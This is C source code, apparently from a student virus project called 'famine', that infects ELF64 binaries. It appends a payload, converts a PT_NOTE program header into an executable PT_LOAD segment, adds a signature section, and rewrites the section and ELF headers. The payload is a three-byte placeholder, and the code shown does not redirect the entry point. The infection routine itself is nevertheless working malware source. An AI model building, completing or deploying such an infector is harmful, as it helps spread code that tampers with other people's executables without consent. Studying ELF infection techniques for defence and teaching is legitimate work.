
#include "includes/famine.h"
#include "includes/lib.h"

#include <linux/elf.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

// --- PAYLOAD ---

// WRITE THE PAYLOAD HERE
const u8_t	payload[] = {
	'\x00', '\x00', '\x00'
};
size_t payload_len = sizeof(payload) / sizeof(payload[0]);

void	*searchSegmentByType(t_ll *head, Elf64_Word searching_type)
{
	for (t_ll *node = head ; node ; node = node->next)
	{
		Elf64_Phdr *ph = node->data;

		if (ph->p_type == searching_type)
			return (ph);
	}
	return (NULL);
}
/*
 * @name   replacePtNote
 * @brief  To let know that our new section exist, we must add our section
 *         entry to the ELF prgram header. We can theoriclly add it manually
 *         but that hard asf because if you add your new entry, you will move
 *         EVERY offset to every section/segment. So to avoid needing to recalculate
 *         eveery offset ive chose to hijack a PT_NOTE entry on the program header.
 *         It's possible because every entry on the program header is 64 bits (including
 *         padding) wide. The content of the segment (where the injected code lives) is
 *         appended after the copied .shstrtab and before the new section header table.
 * @param  stream the stream where to write our entry on the program header
 * @param  info the struct who carry every information about the ELF file
 * @param  new_segment the struct who carry every information about the new
 *         segment like is virtual address, his size and more
 * @return The index of section on the program header table or -1 in case of error
 */
static int	replacePtNote(FILE *stream, t_elf64 **info, const Elf64_Phdr new_segment)
{
	int			index = 0;
	long		saved_pos;

	if (!stream || !*info || !(*info)->program_header)
		return (-1);
	saved_pos = ftell(stream);
	if (saved_pos < 0)
		return (-1);
	for (t_ll *node = (*info)->program_header ; node ; node = node->next)
	{
		Elf64_Phdr *ph = node->data;

		if (ph->p_type == PT_NOTE)
		{
			*ph = new_segment;
			if (fseek(stream, (long)((*info)->header.e_phoff
					+ (u64_t)index * (*info)->header.e_phentsize), SEEK_SET) != 0)
				return (-1);
			if (fwrite(ph, sizeof(char), sizeof(Elf64_Phdr), stream)
				!= sizeof(Elf64_Phdr) || ferror(stream))
				return (-1);
			if (fseek(stream, saved_pos, SEEK_SET) != 0)
				return (-1);
			return (index);
		}
		index++;
	}
	fprintf(stderr, "Error: Cannot find a PT_NOTE section on program header\n");
	return (-1);
}

static bool	writePayload(FILE *stream, t_elf64 **info)
{
	Elf64_Phdr	new_segment = { 0 };
	Elf64_Shdr	new_section = { 0 };
	Elf64_Shdr	*shdr = NULL;
	t_ll		*node = NULL;
	long		current;
	size_t		padding;
	int			ph_index;

	// Initialize our segment
	new_segment.p_type = PT_LOAD;
	new_segment.p_flags = PF_R | PF_X;
	new_segment.p_offset = calculate_align(*(*info)->filesize, 0x1000);
	new_segment.p_vaddr  = calculate_vaddr(*info);
	new_segment.p_paddr = new_segment.p_vaddr;
	new_segment.p_filesz = payload_len;
	new_segment.p_memsz = payload_len;
	new_segment.p_align = 0x1000; // Page size 4096

	// Initialize our section
	new_section.sh_name = (*info)->name_idx;
	new_section.sh_type = SHT_PROGBITS;
	new_section.sh_flags = SHF_ALLOC | SHF_EXECINSTR;
	new_section.sh_offset = new_segment.p_offset;
	new_section.sh_size = new_segment.p_filesz;
	new_section.sh_addr = new_segment.p_vaddr;
	new_section.sh_addralign = 0x10;

	node = createEmptyNode();
	if (!node)
		return (false);
	shdr = malloc(sizeof(Elf64_Shdr));
	if (!shdr)
	{
		free(node);
		return (false);
	}
	*shdr = new_section;
	node->data = shdr;

	if (fseek(stream, 0, SEEK_END) != 0)
	{
		free(shdr);
		free(node);
		return (false);
	}
	current = ftell(stream);
	if (current < 0 || (u64_t)current > new_segment.p_offset)
	{
		free(shdr);
		free(node);
		return (false);
	}
	padding = (size_t)(new_segment.p_offset - (u64_t)current);
	if (!addpadding(stream, padding))
	{
		free(shdr);
		free(node);
		return (false);
	}
	if (fwrite(payload, sizeof(char), payload_len, stream) != payload_len
		|| ferror(stream))
	{
		free(shdr);
		free(node);
		return (false);
	}
	current = ftell(stream);
	if (current < 0)
	{
		free(shdr);
		free(node);
		return (false);
	}
	*(*info)->filesize = (size_t)current;
	ph_index = replacePtNote(stream, info, new_segment);
	if (ph_index < 0)
	{
		free(shdr);
		free(node);
		return (false);
	}
	appendNodeEnd(&(*info)->section_header, node);
	(*info)->header.e_shnum = (*info)->header.e_shnum + 1;
	return (true);
}
/*
 * @name   rewriteHeader
 * @brief  This function rewrite the ELF header using the Elf64_Ehdr header struct
 *         using the t_elf64 struct
 * @param  stream the stream where to write the new header
 * @param  info the t_elf64 struct where the new header is
 * @return The number of bytes written on succes or 0 if an error happen
 */
static size_t	rewriteHeader(FILE *stream, t_elf64 **info)
{
	size_t	written;

	if (!stream || !*info)
		return (0);
	if (fseek(stream, 0, SEEK_SET) != 0)
	{
		fprintf(stderr, "Error: Failed to go at the beginning of the file\n");
		return (0);
	}
	written = fwrite(&(*info)->header, sizeof(char), sizeof(Elf64_Ehdr), stream);
	if (ferror(stream) || written != sizeof(Elf64_Ehdr))
	{
		fprintf(stderr, "Error: Failed to write the new ELF header to the file\n");
		return (0);
	}
	return (written);
}
/*
 * @name   rewriteshtab
 * @brief  This function will rewrite the .shstrtab section where every section
 *         name is. The information of the new strtab is stored on a linked list
 *         of type t_ll
 * @param  stream the stream where the data should be stored
 * @param  info the t_elf64 every information of the file is stored
 * @return The number of bytes written on succes or 0 if an error happen
 * @todo   Split into multiple function, it's actually ugly asf
 */
static size_t	rewriteshtab(FILE *stream, t_elf64 **info)
{
	size_t		written = 0;
	size_t		entry_size = sizeof(Elf64_Shdr);
	size_t		sht_off;
	long		pos;
	t_ll		*ptr;

	if (!stream || !*info || !(*info)->section_header)
		return (0);
	if (fseek(stream, 0, SEEK_END) != 0)
		return (0);
	pos = ftell(stream);
	if (pos < 0)
		return (0);
	sht_off = calculate_align((size_t)pos, 8);
	if (!addpadding(stream, sht_off - (size_t)pos))
		return (0);
	(*info)->header.e_shoff = sht_off;
	ptr = (*info)->section_header;
	while (ptr)
	{
		size_t	n = fwrite(ptr->data, sizeof(char), entry_size, stream);

		if (n != entry_size || ferror(stream))
			return (0);
		written += n;
		ptr = ptr->next;
	}
	return (written);
}
/*
 * @name   appendToshstr
 * @brief  This function append at the end of the .shstrtab the given string
 *         on name_to_add
 * @param  stream the stream where the data should be stored
 * @param  name_to_add the string to add at the end of the .shstrtab
 * @param  info the t_elf64 every information of the file is stored
 * @return The number of bytes written on succes or 0 if an error happen
 * @todo   ned to clean, its ugly asf
 */
static size_t	appendToshstr(FILE *stream, const char *name_to_add, t_elf64 **info)
{
	size_t		add_len;
	size_t		old_size;
	size_t		new_off;
	size_t		readed;
	long		pos;
	unsigned char	*buf;
	t_ll		*ptr;
	Elf64_Shdr	*shstr;

	if (!stream || !name_to_add || !*info)
		return (0);

	// Go to the .shstrtab entry on the secion header table
	ptr = (*info)->section_header;
	for (int i = 0 ; i != (*info)->header.e_shstrndx ; i++)
	{
		if (!ptr)
			return (0);
		ptr = ptr->next;
	}
	if (!ptr || !ptr->data)
		return (0);

	shstr = (Elf64_Shdr *)ptr->data;
	add_len = fn_strlen(name_to_add) + 1;
	old_size = (size_t)shstr->sh_size;
	buf = malloc(old_size + add_len);
	if (!buf)
		return (0);

	if (fseek(stream, (long)shstr->sh_offset, SEEK_SET) != 0)
	{
		free(buf);
		return (0);
	}
	readed = fread(buf, sizeof(char), old_size, stream);
	if (readed != old_size || ferror(stream))
	{
		free(buf);
		return (0);
	}
	memcpy(buf + old_size, name_to_add, add_len);
	if (fseek(stream, 0, SEEK_END) != 0)
	{
		free(buf);
		return (0);
	}
	pos = ftell(stream);
	if (pos < 0)
	{
		free(buf);
		return (0);
	}
	new_off = (size_t)pos;
	if (fwrite(buf, sizeof(char), old_size + add_len, stream) != old_size + add_len
		|| ferror(stream))
	{
		free(buf);
		return (0);
	}
	(*info)->name_idx = shstr->sh_size;
	shstr->sh_offset = new_off;
	shstr->sh_size = old_size + add_len;
	free(buf);
	*(*info)->filesize = ftell(stream);
	return (add_len);
}

static bool	init_infection(FILE *stream, t_elf64 **info)
{
	bool	error = false;

	// Reading the ELF header
	freadFromBeginning(stream, 0, sizeof((*info)->header), &(*info)->header, &error);
	if (error)
		return (false);

	// Reading the ELF section header table
	(*info)->section_header = readHeaderTable(stream, sizeof(Elf64_Shdr), (*info)->header.e_shnum, (*info)->header.e_shoff);
	if (!(*info)->section_header)
		return (false);

	// Reading the ELF program header table
	(*info)->program_header = readHeaderTable(stream, sizeof(Elf64_Phdr), (*info)->header.e_phnum, (*info)->header.e_phoff);
	if (!(*info)->program_header)
		return (false);

	return (true);
}

void	infectElf64(FILE *stream, t_file *file)
{
	t_elf64	*st = file->info;

	if (!init_infection(stream, &st))
		goto epilogue;
	else if (!appendToshstr(stream, SIGNATURE, &st))
		goto epilogue;
	else if (!writePayload(stream, &st))
		goto epilogue;
	else if (!rewriteshtab(stream, &st))
		goto epilogue;
	else if (!rewriteHeader(stream, &st))
		goto epilogue;

	epilogue:
		if (st->program_header)
			destroyList(&st->program_header);
		if (st->section_header)
			destroyList(&st->section_header);
	return;
}
